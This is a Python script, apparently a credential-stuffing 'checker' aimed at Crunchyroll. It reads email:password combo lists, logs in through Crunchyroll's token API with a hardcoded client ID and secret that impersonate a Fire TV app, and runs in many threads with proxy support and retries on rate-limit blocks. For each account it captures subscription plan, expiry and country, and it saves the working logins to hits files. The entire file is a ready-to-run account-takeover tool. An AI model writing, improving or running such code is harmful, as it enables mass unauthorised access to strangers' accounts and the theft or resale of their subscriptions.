import sys
import json
import uuid
import time
import threading
from pathlib import Path
from typing import Dict, List, Tuple, Optional, Any
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

COUNTRY_CODES = {
    "AF": "Afghanistan 🇦🇫", "AX": "Åland Islands 🇦🇽", "AL": "Albania 🇦🇱", "DZ": "Algeria 🇩🇿",
    "AS": "American Samoa 🇦🇸", "AD": "Andorra 🇦🇩", "AO": "Angola 🇦🇴", "AI": "Anguilla 🇦🇮",
    "AQ": "Antarctica 🇦🇶", "AG": "Antigua and Barbuda 🇦🇬", "AR": "Argentina 🇦🇷", "AM": "Armenia 🇦🇲",
    "AW": "Aruba 🇦🇼", "AU": "Australia 🇦🇺", "AT": "Austria 🇦🇹", "AZ": "Azerbaijan 🇦🇿",
    "BS": "Bahamas 🇧🇸", "BH": "Bahrain 🇧🇭", "BD": "Bangladesh 🇧🇩", "BB": "Barbados 🇧🇧",
    "BY": "Belarus 🇧🇾", "BE": "Belgium 🇧🇪", "BZ": "Belize 🇧🇿", "BJ": "Benin 🇧🇯",
    "BM": "Bermuda 🇧🇲", "BT": "Bhutan 🇧🇹", "BO": "Bolivia 🇧🇴", "BQ": "Bonaire 🇧🇶",
    "BA": "Bosnia and Herzegovina 🇧🇦", "BW": "Botswana 🇧🇼", "BV": "Bouvet Island 🇧🇻", "BR": "Brazil 🇧🇷",
    "IO": "British Indian Ocean Territory 🇮🇴", "BN": "Brunei Darussalam 🇧🇳", "BG": "Bulgaria 🇧🇬", "BF": "Burkina Faso 🇧🇫",
    "BI": "Burundi 🇧🇮", "KH": "Cambodia 🇰🇭", "CM": "Cameroon 🇨🇲", "CA": "Canada 🇨🇦",
    "CV": "Cape Verde 🇨🇻", "KY": "Cayman Islands 🇰🇾", "CF": "Central African Republic 🇨🇫", "TD": "Chad 🇹🇩",
    "CL": "Chile 🇨🇱", "CN": "China 🇨🇳", "CX": "Christmas Island 🇨🇽", "CC": "Cocos (Keeling) Islands 🇨🇨",
    "CO": "Colombia 🇨🇴", "KM": "Comoros 🇰🇲", "CG": "Republic Congo 🇨🇬", "CD": "Democratic Congo 🇨🇩",
    "CK": "Cook Islands 🇨🇰", "CR": "Costa Rica 🇨🇷", "CI": "Côte d'Ivoire 🇨🇮", "HR": "Croatia 🇭🇷",
    "CU": "Cuba 🇨🇺", "CW": "Curaçao 🇨🇼", "CY": "Cyprus 🇨🇾", "CZ": "Czech Republic 🇨🇿",
    "DK": "Denmark 🇩🇰", "DJ": "Djibouti 🇩🇯", "DM": "Dominica 🇩🇲", "DO": "Dominican Republic 🇩🇴",
    "EC": "Ecuador 🇪🇨", "EG": "Egypt 🇪🇬", "SV": "El Salvador 🇸🇻", "GQ": "Equatorial Guinea 🇬🇶",
    "ER": "Eritrea 🇪🇷", "EE": "Estonia 🇪🇪", "ET": "Ethiopia 🇪🇹", "FK": "Falkland Islands 🇫🇰",
    "FO": "Faroe Islands 🇫🇴", "FJ": "Fiji 🇫🇯", "FI": "Finland 🇫🇮", "FR": "France 🇫🇷",
    "GF": "French Guiana 🇬🇫", "PF": "French Polynesia 🇵🇫", "TF": "French Southern Territories 🇹🇫", "GA": "Gabon 🇬🇦",
    "GM": "Gambia 🇬🇲", "GE": "Georgia 🇬🇪", "DE": "Germany 🇩🇪", "GH": "Ghana 🇬🇭",
    "GI": "Gibraltar 🇬🇮", "GR": "Greece 🇬🇷", "GL": "Greenland 🇬🇱", "GD": "Grenada 🇬🇩",
    "GP": "Guadeloupe 🇬🇵", "GU": "Guam 🇬🇺", "GT": "Guatemala 🇬🇹", "GG": "Guernsey 🇬🇬",
    "GN": "Guinea 🇬🇳", "GW": "Guinea-Bissau 🇬🇼", "GY": "Guyana 🇬🇾", "HT": "Haiti 🇭🇹",
    "HM": "Heard Island and McDonald Islands 🇭🇲", "VA": "Vatican City 🇻🇦", "HN": "Honduras 🇭🇳", "HK": "Hong Kong 🇭🇰",
    "HU": "Hungary 🇭🇺", "IS": "Iceland 🇮🇸", "IN": "India 🇮🇳", "ID": "Indonesia 🇮🇩",
    "IR": "Iran 🇮🇷", "IQ": "Iraq 🇮🇶", "IE": "Ireland 🇮🇪", "IM": "Isle of Man 🇮🇲",
    "IL": "Israel 🇮🇱", "IT": "Italy 🇮🇹", "JM": "Jamaica 🇯🇲", "JP": "Japan 🇯🇵",
    "JE": "Jersey 🇯🇪", "JO": "Jordan 🇯🇴", "KZ": "Kazakhstan 🇰🇿", "KE": "Kenya 🇰🇪",
    "KI": "Kiribati 🇰🇮", "KP": "North Korea 🇰🇵", "KR": "South Korea 🇰🇷", "KW": "Kuwait 🇰🇼",
    "KG": "Kyrgyzstan 🇰🇬", "LA": "Laos 🇱🇦", "LV": "Latvia 🇱🇻", "LB": "Lebanon 🇱🇧",
    "LS": "Lesotho 🇱🇸", "LR": "Liberia 🇱🇷", "LY": "Libya 🇱🇾", "LI": "Liechtenstein 🇱🇮",
    "LT": "Lithuania 🇱🇹", "LU": "Luxembourg 🇱🇺", "MO": "Macao 🇲🇴", "MK": "North Macedonia 🇲🇰",
    "MG": "Madagascar 🇲🇬", "MW": "Malawi 🇲🇼", "MY": "Malaysia 🇲🇾", "MV": "Maldives 🇲🇻",
    "ML": "Mali 🇲🇱", "MT": "Malta 🇲🇹", "MH": "Marshall Islands 🇲🇭", "MQ": "Martinique 🇲🇶",
    "MR": "Mauritania 🇲🇷", "MU": "Mauritius 🇲🇺", "YT": "Mayotte 🇾🇹", "MX": "Mexico 🇲🇽",
    "FM": "Micronesia 🇫🇲", "MD": "Moldova 🇲🇩", "MC": "Monaco 🇲🇨", "MN": "Mongolia 🇲🇳",
    "ME": "Montenegro 🇲🇪", "MS": "Montserrat 🇲🇸", "MA": "Morocco 🇲🇦", "MZ": "Mozambique 🇲🇿",
    "MM": "Myanmar 🇲🇲", "NA": "Namibia 🇳🇦", "NR": "Nauru 🇳🇷", "NP": "Nepal 🇳🇵",
    "NL": "Netherlands 🇳🇱", "NC": "New Caledonia 🇳🇨", "NZ": "New Zealand 🇳🇿", "NI": "Nicaragua 🇳🇮",
    "NE": "Niger 🇳🇪", "NG": "Nigeria 🇳🇬", "NU": "Niue 🇳🇺", "NF": "Norfolk Island 🇳🇫",
    "MP": "Northern Mariana Islands 🇲🇵", "NO": "Norway 🇳🇴", "OM": "Oman 🇴🇲", "PK": "Pakistan 🇵🇰",
    "PW": "Palau 🇵🇼", "PS": "Palestine 🇵🇸", "PA": "Panama 🇵🇦", "PG": "Papua New Guinea 🇵🇬",
    "PY": "Paraguay 🇵🇾", "PE": "Peru 🇵🇪", "PH": "Philippines 🇵🇭", "PN": "Pitcairn 🇵🇳",
    "PL": "Poland 🇵🇱", "PT": "Portugal 🇵🇹", "PR": "Puerto Rico 🇵🇷", "QA": "Qatar 🇶🇦",
    "RE": "Réunion 🇷🇪", "RO": "Romania 🇷🇴", "RU": "Russia 🇷🇺", "RW": "Rwanda 🇷🇼",
    "BL": "Saint Barthélemy 🇧🇱", "SH": "Saint Helena 🇸🇭", "KN": "Saint Kitts and Nevis 🇰🇳", "LC": "Saint Lucia 🇱🇨",
    "MF": "Saint Martin 🇲🇫", "PM": "Saint Pierre and Miquelon 🇵🇲", "VC": "Saint Vincent and the Grenadines 🇻🇨", "WS": "Samoa 🇼🇸",
    "SM": "San Marino 🇸🇲", "ST": "Sao Tome and Principe 🇸🇹", "SA": "Saudi Arabia 🇸🇦", "SN": "Senegal 🇸🇳",
    "RS": "Serbia 🇷🇸", "SC": "Seychelles 🇸🇨", "SL": "Sierra Leone 🇸🇱", "SG": "Singapore 🇸🇬",
    "SX": "Sint Maarten 🇸🇽", "SK": "Slovakia 🇸🇰", "SI": "Slovenia 🇸🇮", "SB": "Solomon Islands 🇸🇧",
    "SO": "Somalia 🇸🇴", "ZA": "South Africa 🇿🇦", "GS": "South Georgia and South Sandwich Islands 🇬🇸", "SS": "South Sudan 🇸🇸",
    "ES": "Spain 🇪🇸", "LK": "Sri Lanka 🇱🇰", "SD": "Sudan 🇸🇩", "SR": "Suriname 🇸🇷",
    "SJ": "Svalbard and Jan Mayen 🇸🇯", "SZ": "Swaziland 🇸🇿", "SE": "Sweden 🇸🇪", "CH": "Switzerland 🇨🇭",
    "SY": "Syria 🇸🇾", "TW": "Taiwan 🇹🇼", "TJ": "Tajikistan 🇹🇯", "TZ": "Tanzania 🇹🇿",
    "TH": "Thailand 🇹🇭", "TL": "Timor-Leste 🇹🇱", "TG": "Togo 🇹🇬", "TK": "Tokelau 🇹🇰",
    "TO": "Tonga 🇹🇴", "TT": "Trinidad and Tobago 🇹🇹", "TN": "Tunisia 🇹🇳", "TR": "Turkey 🇹🇷",
    "TM": "Turkmenistan 🇹🇲", "TC": "Turks and Caicos Islands 🇹🇨", "TV": "Tuvalu 🇹🇻", "UG": "Uganda 🇺🇬",
    "UA": "Ukraine 🇺🇦", "AE": "United Arab Emirates 🇦🇪", "GB": "United Kingdom 🇬🇧", "US": "United States 🇺🇸",
    "UM": "U.S. Outlying Islands 🇺🇲", "UY": "Uruguay 🇺🇾", "UZ": "Uzbekistan 🇺🇿", "VU": "Vanuatu 🇻🇺",
    "VE": "Venezuela 🇻🇪", "VN": "Vietnam 🇻🇳", "VG": "British Virgin Islands 🇻🇬", "VI": "U.S. Virgin Islands 🇻🇮",
    "WF": "Wallis and Futuna 🇼🇫", "EH": "Western Sahara 🇪🇭", "YE": "Yemen 🇾🇪", "ZM": "Zambia 🇿🇲",
    "ZW": "Zimbabwe 🇿🇼"
}

AUTH_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ACC_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUB_PRODUCTS_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/products"
SUB_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}"

AUTH_HEADERS = {
    "Host": "beta-api.crunchyroll.com",
    "Authorization": "Basic YWJvdGxoMXdlcTByNGxudm5haHo6dWlLSjJqUXRVX0FQYzdZa0hqSWlDTFoyMjhnbGxOY2o=",
    "User-Agent": "Crunchyroll/deviceType: FIRETV; appVersion: 3.67.0; osVersion: 8.1.7.4; model: AFTKA; manufacturer: Amazon; brand: Amazon",
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    "Accept": "application/json",
    "Accept-Charset": "UTF-8",
    "Accept-Encoding": "gzip",
    "Connection": "Keep-Alive"
}

API_HEADERS = {
    "host": "beta-api.crunchyroll.com",
    "User-Agent": AUTH_HEADERS["User-Agent"],
    "connection": "Keep-Alive"
}

def lr_parse(text: str, left: str, right: str) -> str:
    try:
        start = text.index(left) + len(left)
        end = text.index(right, start)
        return text[start:end]
    except ValueError:
        return ""

def safe_json_parse(text: str):
    try:
        return json.loads(text)
    except Exception:
        return {}

def jtoken(data, path: str, default=""):
    if not data or not path:
        return default
    try:
        keys = path.strip("$").strip(".").split(".")
        current = data
        for key in keys:
            if "[" in key and "]" in key:
                name = key[:key.index("[")]
                idx = int(key[key.index("[")+1:key.index("]")])
                current = current[name][idx]
            else:
                current = current[key]
        return str(current) if current is not None else default
    except Exception:
        return default

class ComboLoader:
    SEPARATORS = [":", ";", "|", "\t"]

    @classmethod
    def from_file(cls, file_path: str) -> List[Tuple[str, str]]:
        path = Path(file_path)
        if not path.is_file():
            return []
        content = path.read_text(encoding="utf-8", errors="ignore")
        return cls._parse_text(content)

    @classmethod
    def _parse_text(cls, text: str) -> List[Tuple[str, str]]:
        combos = []
        seen = set()
        for line in text.splitlines():
            line = line.strip()
            if not line or line.startswith(("#", "//", "--")):
                continue
            for sep in cls.SEPARATORS:
                if sep in line:
                    parts = line.split(sep, 1)
                    if len(parts) == 2:
                        email, password = parts[0].strip(), parts[1].strip()
                        if email and password and "@" in email and "." in email.split("@")[-1]:
                            email_lower = email.lower()
                            if email_lower not in seen:
                                seen.add(email_lower)
                                combos.append((email, password))
                        break
        return combos

class CrunchyrollChecker:
    def __init__(self, timeout: int = 15, proxy: Optional[str] = None, max_retries: int = 3):
        self.timeout = timeout
        self.proxy = proxy
        self.max_retries = max_retries
        self._session_pool: Dict[int, requests.Session] = {}

    def _get_session(self) -> requests.Session:
        tid = threading.get_ident()
        if tid not in self._session_pool:
            session = requests.Session()
            session.verify = False
            retry = Retry(
                total=self.max_retries,
                backoff_factor=1.5,
                status_forcelist=[429, 500, 502, 503, 504],
            )
            adapter = HTTPAdapter(max_retries=retry)
            session.mount("https://", adapter)
            session.mount("http://", adapter)
            if self.proxy:
                session.proxies.update({"http": self.proxy, "https": self.proxy})
            self._session_pool[tid] = session
        return self._session_pool[tid]

    def check_account(self, email: str, password: str) -> Tuple[str, Dict[str, Any], str]:
        session = self._get_session()
        device_id = str(uuid.uuid4())
        auth_data = {
            "grant_type": "password",
            "username": email,
            "password": password,
            "scope": "offline_access",
            "client_id": "abotlh1weq0r4lnvnahz",
            "client_secret": "uiKJ2jQtU_APc7YkHjIiCLZ228gllNcj",
            "device_type": "FIRETV",
            "device_id": device_id,
            "device_name": "IncredibleDrops"
        }

        try:
            r = session.post(AUTH_URL, headers=AUTH_HEADERS, data=auth_data, timeout=self.timeout)
            source = r.text
        except Exception:
            return "RETRY", {}, ""

        if any(k in source for k in ("error code: 1015", "just a moment", "too_many_requests")):
            return "RETRY", {}, ""

        if any(k in source for k in (
            "auth.obtain_access_token.missing_required_field",
            "auth.obtain_access_token.invalid_credentials",
            "force_password_reset"
        )) or r.status_code in (401, 400):
            return "FAIL", {}, ""

        auth_json = safe_json_parse(source)
        access_token = auth_json.get("access_token", "")
        if not access_token:
            return "FAIL", {}, ""

        acc_headers = {**API_HEADERS, "authorization": f"Bearer {access_token}"}
        try:
            r_acc = session.get(ACC_URL, headers=acc_headers, timeout=self.timeout)
            acc_source = r_acc.text
        except Exception:
            return "RETRY", {}, ""

        acc_json = safe_json_parse(acc_source)
        email_verified = str(jtoken(acc_json, "$.email_verified", ""))
        account_creation = lr_parse(acc_source, '"created":"', "T")
        if not account_creation:
            created_raw = jtoken(acc_json, "$.created", "")
            account_creation = created_raw.split("T")[0] if "T" in created_raw else created_raw
        external_id = jtoken(acc_json, "$.external_id", "")

        try:
            r_sub = session.get(SUB_PRODUCTS_URL.format(external_id=external_id), headers=acc_headers, timeout=self.timeout)
            sub_source = r_sub.text
        except Exception:
            sub_source = "{}"

        sub_json = safe_json_parse(sub_source)
        items = sub_json.get("items", [])
        if items and len(items) > 0:
            item0 = items[0]
            product = item0.get("product", {})
            plan = str(product.get("sku", ""))
            currency = str(item0.get("currency_code", ""))
            subscribable = str(product.get("is_subscribable", ""))
            free_trial = str(item0.get("active_free_trial", ""))
        else:
            plan = currency = subscribable = free_trial = ""

        try:
            r_sub2 = session.get(SUB_URL.format(external_id=external_id), headers=acc_headers, timeout=self.timeout)
            sub2_source = r_sub2.text
        except Exception:
            sub2_source = "{}"

        sub2_json = safe_json_parse(sub2_source)
        expiry = str(jtoken(sub2_json, "$.next_renewal_date", ""))
        plan_duration = str(jtoken(sub2_json, "$.cycle_duration", ""))
        active = str(jtoken(sub2_json, "$.is_active", ""))
        country_code = str(jtoken(sub2_json, "$.country_code", ""))
        country = COUNTRY_CODES.get(country_code, country_code)

        is_cancelled_raw = '"is_cancelled":true' in sub2_source
        sub_not_found = "Subscription Not Found" in sub2_source

        if is_cancelled_raw or subscribable == "False" or sub_not_found:
            status = "CUSTOM"
        elif subscribable == "True":
            status = "SUCCESS"
        else:
            status = "CUSTOM"

        captures = {
            "EmailVerified": email_verified,
            "AccountCreationDate": account_creation,
            "Plan": plan,
            "Currency": currency,
            "Subscribable": subscribable,
            "FreeTrails": free_trial,
            "Expiry": expiry,
            "PlanDuration": plan_duration,
            "Active": active,
            "Country": country
        }

        cap_parts = [f"{k} = {v}" for k, v in captures.items() if v not in ("", "None", "False")]
        capture_str = f"{email}:{password}" + (" | " + " | ".join(cap_parts) if cap_parts else "")

        return status, captures, capture_str

    def close(self):
        for session in self._session_pool.values():
            session.close()

def main():
    if len(sys.argv) < 2:
        print(f"Usage: python3 {Path(sys.argv[0]).name} <combos.txt> [threads]")
        sys.exit(1)

    combo_file = sys.argv[1]
    threads = int(sys.argv[2]) if len(sys.argv) > 2 else 10

    combos = ComboLoader.from_file(combo_file)
    if not combos:
        print(f"No valid combos found in {combo_file}")
        sys.exit(1)

    total = len(combos)
    checked = 0
    hits = 0
    custom = 0
    fails = 0
    retries = 0
    start_time = time.time()

    checker = CrunchyrollChecker()
    file_lock = threading.Lock()
    stats_lock = threading.Lock()

    def update_stats(status: str):
        nonlocal checked, hits, custom, fails, retries
        with stats_lock:
            checked += 1
            if status == "SUCCESS":
                hits += 1
            elif status == "CUSTOM":
                custom += 1
            elif status == "FAIL":
                fails += 1
            elif status == "RETRY":
                retries += 1

            elapsed = time.time() - start_time
            cpm = int((checked / elapsed) * 60) if elapsed > 0 else 0
            sys.stdout.write(
                f"\rChecked: {checked}/{total} | Hits: {hits} | Custom: {custom} | Fails: {fails} | Retries: {retries} | CPM: {cpm} "
            )
            sys.stdout.flush()

    def process(combo):
        status, caps, capture_str = checker.check_account(combo[0], combo[1])
        with file_lock:
            if status == "SUCCESS":
                with open("hits.txt", "a", encoding="utf-8") as out:
                    out.write(capture_str + "\n")
            elif status == "CUSTOM":
                with open("custom.txt", "a", encoding="utf-8") as out:
                    out.write(capture_str + "\n")
            elif status == "RETRY":
                with open("retries.txt", "a", encoding="utf-8") as out:
                    out.write(f"{combo[0]}:{combo[1]}\n")
        update_stats(status)

    try:
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = [executor.submit(process, combo) for combo in combos]
            for future in as_completed(futures):
                future.result()
    finally:
        checker.close()

    print(f"\nDone! Checked {checked} combos | Hits: {hits} | Custom: {custom} | Fails: {fails} | Retries: {retries}")

if __name__ == "__main__":
    main()
